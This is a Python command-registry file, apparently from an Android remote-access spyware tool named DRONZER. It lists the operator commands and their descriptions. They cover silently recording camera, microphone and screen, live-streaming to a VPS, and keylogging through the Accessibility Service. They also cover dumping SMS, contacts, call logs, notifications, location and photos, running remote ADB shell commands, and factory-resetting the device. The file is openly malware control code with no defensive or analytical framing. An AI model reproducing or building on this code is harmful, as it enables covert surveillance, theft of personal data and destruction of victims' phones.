"""
Master Registry of all 48 DRONZER Commands, schemas, and metadata.
"""

import os
from typing import Dict
try:
    from src.core.models import CommandCategory, OutputType, DronzerCommandDefinition
except (ImportError, ModuleNotFoundError):
    from core.models import CommandCategory, OutputType, DronzerCommandDefinition  # type: ignore

_DEFAULT_VPS_IP = os.environ.get("DRONZER_VPS_IP", "<VPS_IP>")

COMMAND_REGISTRY: Dict[str, DronzerCommandDefinition] = {
    # [ 1. TARGET MANAGEMENT ]
    "devices": DronzerCommandDefinition(
        name="devices",
        syntax="!devices",
        category=CommandCategory.TARGET_MANAGEMENT,
        description="List all online devices, battery status, and network details",
    ),
    "select": DronzerCommandDefinition(
        name="select",
        syntax="!select <id> [ip]",
        category=CommandCategory.TARGET_MANAGEMENT,
        description="Select active target device and initiate automatic stream connection",
        requires_arg=True,
        default_arg=f"DRONZER-DEV-01 {_DEFAULT_VPS_IP}",
    ),
    "switch": DronzerCommandDefinition(
        name="switch",
        syntax="!switch <id> [ip]",
        category=CommandCategory.TARGET_MANAGEMENT,
        description="Switch active target device to a different connected unit",
        requires_arg=True,
        default_arg=f"DRONZER-DEV-02 {_DEFAULT_VPS_IP}",
    ),
    "all": DronzerCommandDefinition(
        name="all",
        syntax="!all",
        category=CommandCategory.TARGET_MANAGEMENT,
        description="Activate and target all connected online devices simultaneously",
    ),
    "wake": DronzerCommandDefinition(
        name="wake",
        syntax="!wake <id>",
        category=CommandCategory.TARGET_MANAGEMENT,
        description="Send FCM high-priority wake ping to wake device from doze mode",
        requires_arg=True,
        default_arg="DRONZER-DEV-01",
    ),
    "relay": DronzerCommandDefinition(
        name="relay",
        syntax="!relay <target_device_id> <message_or_command>",
        category=CommandCategory.TARGET_MANAGEMENT,
        description="Relay a peer-to-peer message or command from one client to another through the server",
        requires_arg=True,
        default_arg="DRONZER-DEV-02 ping",
    ),

    # [ 2. SURVEILLANCE & RECORDING ]
    "scam": DronzerCommandDefinition(
        name="scam",
        syntax="!scam",
        category=CommandCategory.SURVEILLANCE_RECORDING,
        description="Record camera video and ambient microphone audio silently",
    ),
    "stop1": DronzerCommandDefinition(
        name="stop1",
        syntax="!stop1",
        category=CommandCategory.SURVEILLANCE_RECORDING,
        description="Stop camera recording and trigger video file upload",
        output_type=OutputType.VIDEO_BASE64,
    ),
    "ssc": DronzerCommandDefinition(
        name="ssc",
        syntax="!ssc",
        category=CommandCategory.SURVEILLANCE_RECORDING,
        description="Record device screen capture video with internal audio",
    ),
    "stop2": DronzerCommandDefinition(
        name="stop2",
        syntax="!stop2",
        category=CommandCategory.SURVEILLANCE_RECORDING,
        description="Stop screen recording and trigger capture video upload",
        output_type=OutputType.VIDEO_BASE64,
    ),
    "c1": DronzerCommandDefinition(
        name="c1",
        syntax="!c1",
        category=CommandCategory.SURVEILLANCE_RECORDING,
        description="Capture instantaneous snapshot from front-facing camera",
        output_type=OutputType.IMAGE_BASE64,
    ),
    "c2": DronzerCommandDefinition(
        name="c2",
        syntax="!c2",
        category=CommandCategory.SURVEILLANCE_RECORDING,
        description="Capture instantaneous snapshot from rear-facing camera",
        output_type=OutputType.IMAGE_BASE64,
    ),
    "audio": DronzerCommandDefinition(
        name="audio",
        syntax="!audio",
        category=CommandCategory.SURVEILLANCE_RECORDING,
        description="Record ambient microphone audio in background",
    ),
    "stop4": DronzerCommandDefinition(
        name="stop4",
        syntax="!stop4",
        category=CommandCategory.SURVEILLANCE_RECORDING,
        description="Stop audio recording and upload audio file",
        output_type=OutputType.AUDIO_BASE64,
    ),
    "monster": DronzerCommandDefinition(
        name="monster",
        syntax="!monster",
        category=CommandCategory.SURVEILLANCE_RECORDING,
        description="Start multi-camera monster mode (rapid snapshots across all lenses)",
        output_type=OutputType.IMAGE_BASE64,
    ),
    "stop3": DronzerCommandDefinition(
        name="stop3",
        syntax="!stop3",
        category=CommandCategory.SURVEILLANCE_RECORDING,
        description="Stop multi-camera monster mode",
    ),
    "ss": DronzerCommandDefinition(
        name="ss",
        syntax="!ss",
        category=CommandCategory.SURVEILLANCE_RECORDING,
        description="Capture instantaneous high-resolution screenshot",
        output_type=OutputType.IMAGE_BASE64,
    ),
    "livestream": DronzerCommandDefinition(
        name="livestream",
        syntax="!livestream [ip]",
        category=CommandCategory.SURVEILLANCE_RECORDING,
        description="Start live WebRTC / RTMP video stream to VPS server",
        default_arg=_DEFAULT_VPS_IP,
    ),
    "stopstream": DronzerCommandDefinition(
        name="stopstream",
        syntax="!stopstream",
        category=CommandCategory.SURVEILLANCE_RECORDING,
        description="Stop active live video and audio stream",
    ),
    "switchstreamcam": DronzerCommandDefinition(
        name="switchstreamcam",
        syntax="!switchstreamcam",
        category=CommandCategory.SURVEILLANCE_RECORDING,
        description="Toggle between front and rear cameras during live stream",
    ),

    # [ 3. MONITORING & LOGGING ]
    "logs": DronzerCommandDefinition(
        name="logs",
        syntax="!logs",
        category=CommandCategory.MONITORING_LOGGING,
        description="Start background keystroke recorder via Accessibility Service",
    ),
    "stop5": DronzerCommandDefinition(
        name="stop5",
        syntax="!stop5",
        category=CommandCategory.MONITORING_LOGGING,
        description="Stop keystroke recorder and exfiltrate keylog buffer",
    ),
    "scrscr": DronzerCommandDefinition(
        name="scrscr",
        syntax="!scrscr",
        category=CommandCategory.MONITORING_LOGGING,
        description="Start real-time on-screen text content scraping",
    ),
    "stop6": DronzerCommandDefinition(
        name="stop6",
        syntax="!stop6",
        category=CommandCategory.MONITORING_LOGGING,
        description="Stop on-screen text content scraping",
    ),

    # [ 4. DATA EXFILTRATION ]
    "location": DronzerCommandDefinition(
        name="location",
        syntax="!location",
        category=CommandCategory.DATA_EXFILTRATION,
        description="Fetch real-time GPS coordinates, reverse geocoded address and accuracy",
    ),
    "calllogs": DronzerCommandDefinition(
        name="calllogs",
        syntax="!calllogs",
        category=CommandCategory.DATA_EXFILTRATION,
        description="Dump incoming, outgoing and missed call logs history",
    ),
    "contacts": DronzerCommandDefinition(
        name="contacts",
        syntax="!contacts",
        category=CommandCategory.DATA_EXFILTRATION,
        description="Dump entire saved device contact address book",
    ),
    "sms": DronzerCommandDefinition(
        name="sms",
        syntax="!sms",
        category=CommandCategory.DATA_EXFILTRATION,
        description="Export and dump full SMS inbox and sent message threads",
    ),
    "notifs": DronzerCommandDefinition(
        name="notifs",
        syntax="!notifs",
        category=CommandCategory.DATA_EXFILTRATION,
        description="Dump active and intercepted system notifications",
    ),
    "gallery": DronzerCommandDefinition(
        name="gallery",
        syntax="!gallery",
        category=CommandCategory.DATA_EXFILTRATION,
        description="Index and list device gallery photos, videos and DCIM files",
    ),
    "getimg": DronzerCommandDefinition(
        name="getimg",
        syntax="!getimg <path>",
        category=CommandCategory.DATA_EXFILTRATION,
        description="Exfiltrate specific image or file from device storage by path",
        requires_arg=True,
        default_arg="/storage/emulated/0/DCIM/Camera/IMG_20261110_001.jpg",
        output_type=OutputType.IMAGE_BASE64,
    ),

    # [ 5. REMOTE ADB & TERMINAL ]
    "adb": DronzerCommandDefinition(
        name="adb",
        syntax="!adb <cmd>",
        category=CommandCategory.REMOTE_ADB,
        description="Execute raw ADB shell command on device via wireless debugging",
        requires_arg=True,
        default_arg="pm list packages -3",
    ),
    "adb_port": DronzerCommandDefinition(
        name="adb_port",
        syntax="!adb_port [port]",
        category=CommandCategory.REMOTE_ADB,
        description="Inspect or manually override active wireless debugging port",
        default_arg="5555",
    ),
    "adb_pair": DronzerCommandDefinition(
        name="adb_pair",
        syntax="!adb_pair <port> <code>",
        category=CommandCategory.REMOTE_ADB,
        description="Pair device with wireless debugging using port and pairing code",
        requires_arg=True,
        default_arg="37123 654321",
    ),
    "adb_toggle": DronzerCommandDefinition(
        name="adb_toggle",
        syntax="!adb_toggle",
        category=CommandCategory.REMOTE_ADB,
        description="Automatically toggle wireless debugging via UI Accessibility Service",
    ),

    # [ 6. SYSTEM CONTROL ]
    "info": DronzerCommandDefinition(
        name="info",
        syntax="!info",
        category=CommandCategory.SYSTEM_CONTROL,
        description="Dump detailed hardware, OS, battery, network, telephony and display specs",
    ),
    "sensors": DronzerCommandDefinition(
        name="sensors",
        syntax="!sensors",
        category=CommandCategory.SYSTEM_CONTROL,
        description="Dump real-time readings for accelerometer, gyro, magnetometer and light",
    ),
    "permissions": DronzerCommandDefinition(
        name="permissions",
        syntax="!permissions",
        category=CommandCategory.SYSTEM_CONTROL,
        description="Check status of all app runtime and sensitive system permissions",
    ),
    "sys_get": DronzerCommandDefinition(
        name="sys_get",
        syntax="!sys_get",
        category=CommandCategory.SYSTEM_CONTROL,
        description="Export system settings and current toggles in JSON format",
        output_type=OutputType.JSON,
    ),
    "sys_set": DronzerCommandDefinition(
        name="sys_set",
        syntax="!sys_set <setting> <val>",
        category=CommandCategory.SYSTEM_CONTROL,
        description="Configure setting: wifi/bluetooth/brightness/flashlight/airplane/location/volume",
        requires_arg=True,
        default_arg="flashlight on",
    ),
    "vibrate": DronzerCommandDefinition(
        name="vibrate",
        syntax="!vibrate",
        category=CommandCategory.SYSTEM_CONTROL,
        description="Vibrate device haptic motor for 1000 milliseconds",
    ),
    "clc": DronzerCommandDefinition(
        name="clc",
        syntax="!clc",
        category=CommandCategory.SYSTEM_CONTROL,
        description="Clear internal cache and delete temporary recorded files",
    ),
    "reset": DronzerCommandDefinition(
        name="reset",
        syntax="!reset",
        category=CommandCategory.SYSTEM_CONTROL,
        description="Initiate Factory Reset verification request",
        is_destructive=True,
    ),
    "confirm_reset": DronzerCommandDefinition(
        name="confirm_reset",
        syntax="!confirm_reset",
        category=CommandCategory.SYSTEM_CONTROL,
        description="Execute immediate factory reset wipe via Device Admin receiver",
        is_destructive=True,
    ),
    "cancel_reset": DronzerCommandDefinition(
        name="cancel_reset",
        syntax="!cancel_reset",
        category=CommandCategory.SYSTEM_CONTROL,
        description="Cancel pending Factory Reset confirmation",
    ),
    "exit": DronzerCommandDefinition(
        name="exit",
        syntax="!exit",
        category=CommandCategory.SYSTEM_CONTROL,
        description="Gracefully close active socket terminal session",
    ),
    "help": DronzerCommandDefinition(
        name="help",
        syntax="!help",
        category=CommandCategory.SYSTEM_CONTROL,
        description="Display DRONZER command center manual and command listing",
    ),

    # [ 7. HANDSHAKE & SIGNALING ]
    "yes": DronzerCommandDefinition(
        name="yes",
        syntax="!yes",
        category=CommandCategory.HANDSHAKE,
        description="Send positive confirmation signal to host to open GUI",
    ),
    "no": DronzerCommandDefinition(
        name="no",
        syntax="!no",
        category=CommandCategory.HANDSHAKE,
        description="Send negative cancellation signal for host GUI",
    ),
}

